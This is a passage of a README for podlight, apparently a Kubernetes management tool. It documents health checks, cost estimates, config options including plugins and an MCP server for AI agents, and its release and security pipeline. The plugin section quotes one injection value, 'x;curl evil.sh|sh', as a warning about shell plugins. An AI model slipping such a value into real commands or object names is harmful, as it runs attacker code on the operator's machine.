`podlight doctor` checks the current namespace (`-n NS`, `-A` for all) plus the nodes. It prints a report and exits with status 1 if it found any error, or 2 if it could not list anything (no access, or the API server is unreachable), so it can gate a CI pipeline. Kinds it may not list are named in the report and on stderr. Use `-o json` for machine-readable output.

```
podlight doctor -n prod
podlight doctor -A -o json > report.json
```

| Kind | Errors | Warnings | Info |
| --- | --- | --- | --- |
| Pod | failed; container in CrashLoopBackOff, ImagePullBackOff and similar | not managed by a controller; pending for over 5 minutes; 3+ restarts; OOMKilled; running but not ready; unpinned image (`latest` or no tag); no CPU/memory requests; no memory limit; serves ports without a readiness probe; privileged; host network/PID/IPC | no liveness probe; `runAsNonRoot` not set; default service account |
| Deployment, StatefulSet, DaemonSet | no replicas available; rollout stalled | some replicas unavailable; DaemonSet pods misscheduled | scaled to 0 |
| Service | selector matches no pods; named target port not found | no ready pods | no selector; LoadBalancer has no address yet |
| Ingress | backend service missing; TLS secret missing | | |
| Secret (`kubernetes.io/tls`) | certificate expired | certificate expires within 14 days; not valid yet | certificate expires within 30 days (left out when cert-manager renews it); `tls.crt` unreadable |
| Certificate (cert-manager, when installed) | | `Ready` is `False` (with its reason) | |

For a TLS Secret, podlight reads the first certificate in `tls.crt` (the leaf) itself, with no openssl needed; the finding names its CN (or first DNS name), the Ingresses that use it and the cert-manager Certificate that manages it. The Secret list's wide columns (`w` in the terminal, **wide** in the web UI) add `EXPIRES` for TLS Secrets: `in 9d`, `3d ago`, `?` when unreadable.
| PersistentVolumeClaim | volume lost | claim not bound | not mounted by any pod |
| ConfigMap, Secret | | | not referenced by any pod (or by an ingress, for secrets) |
| Job, CronJob | | job failed | cronjob suspended |
| Node | not Ready; memory, disk or PID pressure | cordoned; CPU or memory at 90% or more of allocatable | |

In an all-namespace scan, system namespaces (`kube-system`, `kube-public`, `kube-node-lease`, `local-path-storage`) report only real failures. Their info findings and configuration checks are left out: missing limits or probes, privileged, host namespaces, root, default service account, `latest` tags, unused objects. The report says how many it hid. Scan a system namespace by name (`-n kube-system`) to see everything.

Scoring: each object counts 100 if it has no findings or only info, 50 if its worst finding is a warning, and 0 if it has an error. A kind's score is the average over its objects. The overall score is the average of the kind scores, so every kind counts the same. With `--weight objects` (or `doctor: {weight: objects}` in the config, or `W` in a doctor view) it is the average over all objects instead, so a namespace with many objects is not lifted by kinds that hold one object each. The report shows both scores. The grade comes from the chosen score: A ≥ 90, B ≥ 80, C ≥ 70, D ≥ 60, E ≥ 50, F below that. Kinds that RBAC does not let you list are skipped and shown as skipped.

## Cost

`podlight cost` estimates a monthly bill for the pods in scope (`-n NS`, or `-A` for all namespaces; `--by-namespace` groups the rows by namespace). It uses the same rule as OpenCost:

- Each pod is charged for the larger of its request and its actual usage. CPU and memory are counted separately.
- Usage comes from metrics-server.
- Prices are flat rates per vCPU-hour and per GiB-hour, over 730 hours a month.

Usage is averaged over time rather than taken from a single reading. In the TUI, cost uses the metrics history podlight already keeps (up to 15 minutes since it started). On the command line, `--sample 5m` polls metrics-server every 5 seconds for that long and averages each pod. Without `--sample`, the CLI uses one sample. Reports state which basis they used.

The **idle** column is what pods request but do not use, which is what you could save by lowering requests. Efficiency is the share of the charged cost that is actually used. Over a short window they are still a hint, not a measurement: sample longer (`--sample 15m`) before cutting requests.

The default rates are OpenCost's: $0.031611 per vCPU-hour and $0.004237 per GiB-hour. Set your own with `--cpu-price`, `--mem-price` and `--currency`, or with the environment variables `PODLIGHT_CPU_PRICE`, `PODLIGHT_MEM_PRICE` and `PODLIGHT_CURRENCY`. The environment variables also apply to the UI.

```
podlight cost -A --by-namespace
podlight cost -n shop --sample 5m
PODLIGHT_CURRENCY=฿ podlight cost -n prod --cpu-price 1.1 --mem-price 0.15 -o json
```

## Config

podlight reads an optional YAML file:
1. `--config PATH` or `$PODLIGHT_CONFIG`, if given.
2. Otherwise `$XDG_CONFIG_HOME/podlight/config.yaml`.
3. Otherwise `~/.config/podlight/config.yaml`.

If the file is invalid, podlight starts without it and says why in the footer.

```yaml
aliases:                 # :dp opens deployments; extra words are kept (:dp all)
  dp: deployments
  sys: pods kube-system
hotkeys:                 # a key runs a : command
  ctrl-n: nodes
  "1": pods
plugins:                 # a key runs a command against the selected row
  - name: dive
    key: ctrl-i          # one character, ctrl-x, alt-x or f1-f12
    scopes: [containers] # resources (pods, Deployment), containers, or all
    command: dive
    args: [$IMAGE]
    confirm: false       # ask first
    background: false    # true: run without the terminal, show its first line
    dangerous: false     # true: refused in --readonly
theme: nord              # a built-in theme, see Themes below (default: terminal)
skin:                    # single colors over the theme's: names or #rrggbb
  accent: cyan
  key: magenta
  label: yellow
  mark: lightmagenta
columns:                 # which columns a resource shows, in order
  pods: [NAME, STATUS, NODE, AGE]
doctor:
  weight: objects        # overall score: kinds (default) or objects
favorites: [prod, staging, "shop,shop-db"]   # namespaces (or sets) on the keys 1-9 (default: the ones visited)
watch: false             # lists poll every 2s instead of watching the API server (default true)
mouse: true              # the terminal UI takes the mouse (default false; :mouse toggles it)
start: xray              # the first view, as a : command (pods, "xray shop", helm...); -c wins over it
update_check: false      # never ask GitHub for a newer podlight (default true; PODLIGHT_NO_UPDATE_CHECK=1 too)
notify: desktop          # tell new warnings: off (default), bell, terminal (OSC 9) or desktop; :notify changes it
mcp:                     # the MCP server for AI agents
  readonly: true         # always read-only, as with --readonly (default false)
  port: 7787             # --mcp-port wins
  tools: [read, scale]   # only these tools (default: all); names, prefix*, read or write
  disable: [exec, "helm_*", decode_secret]   # turned off, even if tools lists them
```

`podlight mcp --list` prints every MCP tool and whether it reads or writes. A name in `mcp.tools` or `mcp.disable` that matches no tool is an error, so a typo does not leave a tool on. The `mcp` section can only make the server stricter, so while the file has an error the MCP server does not start. The terminal UI reads the file again each time `:mcp` starts the server, and `:mcp tools` edits this section for you (writing tools by name).

In plugin arguments, podlight replaces these variables:
- `$NAME`, `$NAMESPACE`, `$CONTEXT`, `$KIND`, `$RESOURCE`, `$POD` and `$CONTAINER`.
- Every column of the row, named in upper case with `_` for spaces (`$IMAGE`, `$NODE`, `$STATUS`).

A name has to match whole: `$NAMES` and `$NODE_ENV` are not `$NAME` and `$NODE` and stay as written, while `$NAMESPACE_$NAME` and `$NAME_log` are the variable and more text.

The command runs directly, not through a shell, and each variable becomes part of one argument, so a value cannot add arguments or commands; a value that would start an argument with `-` (and so be read as a flag, such as kubectl's `--server`) is refused. The web page and MCP clients only say which object a plugin runs on: podlight reads the values from the API server itself, and runs a plugin only on the resources in its `scopes` (one for podlight's own views, such as `helm`, runs in the terminal UI only).

A plugin that runs a shell itself needs more care: names, labels and images come from whoever can create objects in the cluster, and a value such as `x;curl evil.sh|sh` would run inside `sh -c "echo $STATUS"`. When the command is a shell, podlight refuses to put a value with spaces, quotes or other characters that the shell reads into the script after `-c`. It cannot know the other programs that run their arguments in a shell (`ssh`, `watch`, `env sh -c`), so give those no column that others can write. To use any value in a script, pass it as the shell's own argument and quote it there:

```yaml
    command: sh
    args: ["-c", 'kubectl logs "$1" -n "$2" | less', "sh", $NAME, $NAMESPACE]
```

Hotkeys and plugin keys take precedence over the built-in keys, and plugins are listed in the `ctrl-p` palette.

### Themes

`:theme` lists the built-in themes beside a sample screen (pods in every state, a doctor list, charts, badges and a search match) drawn in the theme under the cursor; moving through them previews each one on that sample and the whole screen, `enter` keeps it and writes `theme: NAME` into the config file, and `esc` returns to the one you had. `:theme NAME` switches straight away. The web UI's **Config** page picks from the same list, and both read `theme:` when they start.

| Theme | Kind |
| --- | --- |
| `terminal` | your terminal's 16 colors and background (default) |
| `dracula`, `nord`, `gruvbox-dark`, `catppuccin-mocha`, `catppuccin-macchiato`, `catppuccin-frappe`, `tokyo-night`, `tokyo-night-storm`, `one-dark`, `monokai`, `github-dark`, `solarized-dark`, `rose-pine`, `everforest-dark`, `sonokai`, `kanagawa`, `night-owl`, `darcula`, `ayu-dark`, `ayu-mirage`, `nightfox`, `iceberg-dark`, `flexoki-dark`, `cobalt2`, `poimandres`, `oxocarbon` | dark |
| `solarized-light`, `catppuccin-latte`, `github-light`, `one-light`, `gruvbox-light`, `rose-pine-dawn`, `ayu-light`, `dayfox`, `iceberg-light`, `flexoki-light` | light |
| `high-contrast` | bright colors on black |
| `green-screen`, `amber-screen` | an old green or amber phosphor terminal: one color, and the brighter a row glows, the more urgent it is |
| `mono` | black and white; its one accent (cyan) marks errors and the selection, and healthy rows stay plain so problems stand out |

Every theme but `terminal` and `mono` paints its own background in 24-bit color, so it looks the same whatever the terminal's palette (the terminal needs truecolor support, which most have). Their text keeps at least 4.5:1 contrast with the background, and status colors 3:1 (a test checks it); the Solarized, Catppuccin Latte, Rosé Pine Dawn, ayu light and Iceberg light accents are darkened a little to get there. The colors come from each theme's own published palette; [THIRD_PARTY_THEMES.md](THIRD_PARTY_THEMES.md) credits every one with its copyright and license (MIT, or Apache-2.0 for Darcula), and ships in the release archive. `skin:` colors still apply over any theme.

## Releasing

<details>
<summary>How a release is gated, built and published</summary>

When to release: every release asks each Homebrew user to upgrade, so features are batched. A release goes out about weekly, or once two or three worthwhile features have collected on `main`. Three cases go out at once:
- a security fix, such as a dependency advisory;
- a bug that makes podlight unusable or could damage a cluster;
- a broken latest release, for example one `brew install` fails on.

A failing weekly Security run is the usual signal for the first case: fix it, then release.

With each new Kubernetes minor release, check the table of removed APIs in `src/deprecations.rs` against the [deprecation guide](https://kubernetes.io/docs/reference/using-api/deprecation-guide/) and set `CHECKED_THROUGH` to that minor, so `:deprecations` keeps knowing what the next upgrade removes.

A dry run: start the Release workflow by hand on a branch (Actions → Release → Run workflow, or `gh workflow run release.yml --ref BRANCH`). It runs the gates, builds and brew-checks the archives, and publishes nothing.

How a release runs:

1. On a branch `release/0.1.0`, set `version` in `Cargo.toml` (and `Cargo.lock`) and commit it. Merge the branch into `main` with `git merge --no-ff`, push `main`, and push a matching tag: `git tag v0.1.0 && git push origin v0.1.0`. A version with a suffix, such as `0.1.0-alpha.1`, is published as a pre-release; the tap still gets its formula, so `brew install` follows the newest tag either way.
2. `.github/workflows/release.yml` first runs its gates on the tagged commit; if any fails, nothing is published and the tap is not touched:
   - the tag is a commit on `main` and matches `Cargo.toml`, and the source passes `cargo fmt --check`, clippy with `-D warnings` and the tests, built without CI's cache;
   - `security.yml`: `cargo audit`, `cargo deny` and zizmor (below);
   - `codeql.yml` analyzes the tagged commit, and no code scanning alert may be open for it (a false positive has to be dismissed with a reason in the Security tab first).
3. It builds macOS and Linux binaries (arm64 and x86_64; the Linux ones in AlmaLinux 8, so they need only glibc 2.28, as on RHEL 8, Debian 10 and Ubuntu 20.04 or newer; both macOS ones in one job, since macOS runners are the scarce ones) and checks each is for the right CPU and, where the runner can run it, reports the tagged version. On macOS and on x86_64 Linux the same job then installs the release formula pointed at its own archives (`file://`), runs `brew test` and `brew audit --strict`, so a formula brew users could not install stops the release before anything is published. Each archive gets a build attestation.
4. Before publishing, it checks every archive against its checksum and attestation and that it holds exactly `podlight`, `LICENSE`, `README.md` and `THIRD_PARTY_THEMES.md`, and that `podlight.rb` (the formula from `packaging/homebrew/formula.sh`) points only at this release's archives with those checksums. Then it publishes the GitHub Release with the archives and the formula. Its notes come from `packaging/release-notes.sh`: the line each branch merged since the previous tag carries (`feat(prompt): autocomplete ... (#55)`), grouped as new, fixes and other changes. Write that line as the merge message's first paragraph after the subject, or as `- ` bullets for a batch; later paragraphs (the edge cases left) are not used. A stable release tag is compared with the previous stable one (anything else with the nearest tag), `#55` is written `roadmap 55` so GitHub does not link an issue, and an unknown ref fails the script. The source job runs the script too, so a trial run on a branch tries it. `packaging/release-notes.sh main` previews the notes of the next release.
5. The `tap` job then commits the formula to `wutiphong/homebrew-tap`. It runs in the `release` environment, which only `v*` tags may use and which waits for the maintainer's approval (Actions → the run → Review deployments); its `TAP_GITHUB_TOKEN` secret, a fine-grained token that can write only to the tap, exists only there, so no other job can read it. Without the secret, copy `podlight.rb` from the release into the tap's `Formula/` folder.

Security checks also run on their own:
- `.github/workflows/security.yml` runs `cargo audit` (RustSec advisories for every crate in `Cargo.lock`), `cargo deny` (`deny.toml`: the same advisories plus yanked crates, licenses outside an allowed list, and any crate not from crates.io) and `zizmor` (workflow mistakes: injection, leaked credentials, cache poisoning, unpinned actions). zizmor is installed only from the wheels whose hashes `.github/tools/requirements.txt` lists, and runs offline with no token. It runs weekly, on changes to the dependencies or workflows, and before every release.
- `.github/workflows/codeql.yml` runs CodeQL (`security-extended` queries) on the Rust code and the workflows on every push to `main`, pull request and weekly; findings are code scanning alerts.
- Release builds use no cache shared with CI. Actions are pinned to commit SHAs; Dependabot proposes updates monthly in one pull request (and zizmor's, with new hashes), and security updates (Actions and crates) as soon as an advisory appears. Secret scanning with push protection is on for the repository. Rulesets let only an admin create, move or delete `v*` tags, and refuse force pushes to and deletion of `main`.

</details>

## Roadmap

What is done, what is planned and known limitations: [ROADMAP.md](ROADMAP.md).

## Layout

<details>
<summary>Where the code lives</summary>

- `src/k8s.rs`: connection, discovery, Table listing, YAML, delete, describe, log streaming
- `src/app.rs`: state, view stack, background tasks; `src/app/` splits its methods (keys, commands, actions, loading, messages, explain, web/MCP)
- `src/ui.rs`: rendering (header, tables, text views, popups)
- `src/cost.rs`: cost model and the text report
- `src/config.rs`: config file: aliases, hotkeys, plugins, theme and skin, columns
- `src/theme.rs`: the built-in color themes, shared by the terminal UI and the web UI
- `src/bench.rs`: HTTP benchmark through a port-forward
- `src/clipboard.rs`: copy through OSC 52, plus pbcopy/wl-copy/xclip when local
- `src/rbac.rs`: role rules, binding subjects, policies, who-can
- `src/relations.rs`: owner, used-by and xray lookups
- `src/helm.rs`: reads Helm releases from their storage Secrets, runs `helm` for install, upgrade, rollback, uninstall, chart search and repositories
- `src/doctor.rs`: health checks, scoring, and the text report
- `src/x509.rs`: the small DER reader behind the certificate checks (validity dates, CN, first DNS name)
- `src/main.rs`: arguments, event loop, and suspending the terminal for shell and edit
- `src/web.rs`: the web UI server (127.0.0.1, token, JSON API, log streaming); `src/web/`: the page it embeds

</details>

## Disclaimer

podlight is provided "as is", without warranty of any kind, as the [LICENSE](LICENSE) says. You use it at your own risk.

- It acts on your cluster with your kubeconfig's permissions. Deletes, kills, drains, rollbacks, scaling, Helm upgrades and uninstalls, and the actions of the web UI and the MCP server really change the cluster. Check the context and namespace before confirming, and use `--readonly` (or `PODLIGHT_READONLY=1`) on clusters you must not touch.
- The MCP server lets an AI agent call these tools. What the agent does is your responsibility: start it read-only unless you need writes, and review what it asks to run.
- The doctor's grades and findings are heuristics, not a security audit or a compliance check. The cost view is an estimate from default or configured prices and sampled usage, not a bill.
- podlight is an independent project. It is not affiliated with or endorsed by the Kubernetes project, the CNCF, Helm or any cloud provider; their names are used only to say what podlight works with.

## License

MIT, see [LICENSE](LICENSE).

The web UI embeds [xterm.js](https://github.com/xtermjs/xterm.js) and its fit addon (MIT, see `src/web/vendor/LICENSE-xterm`).
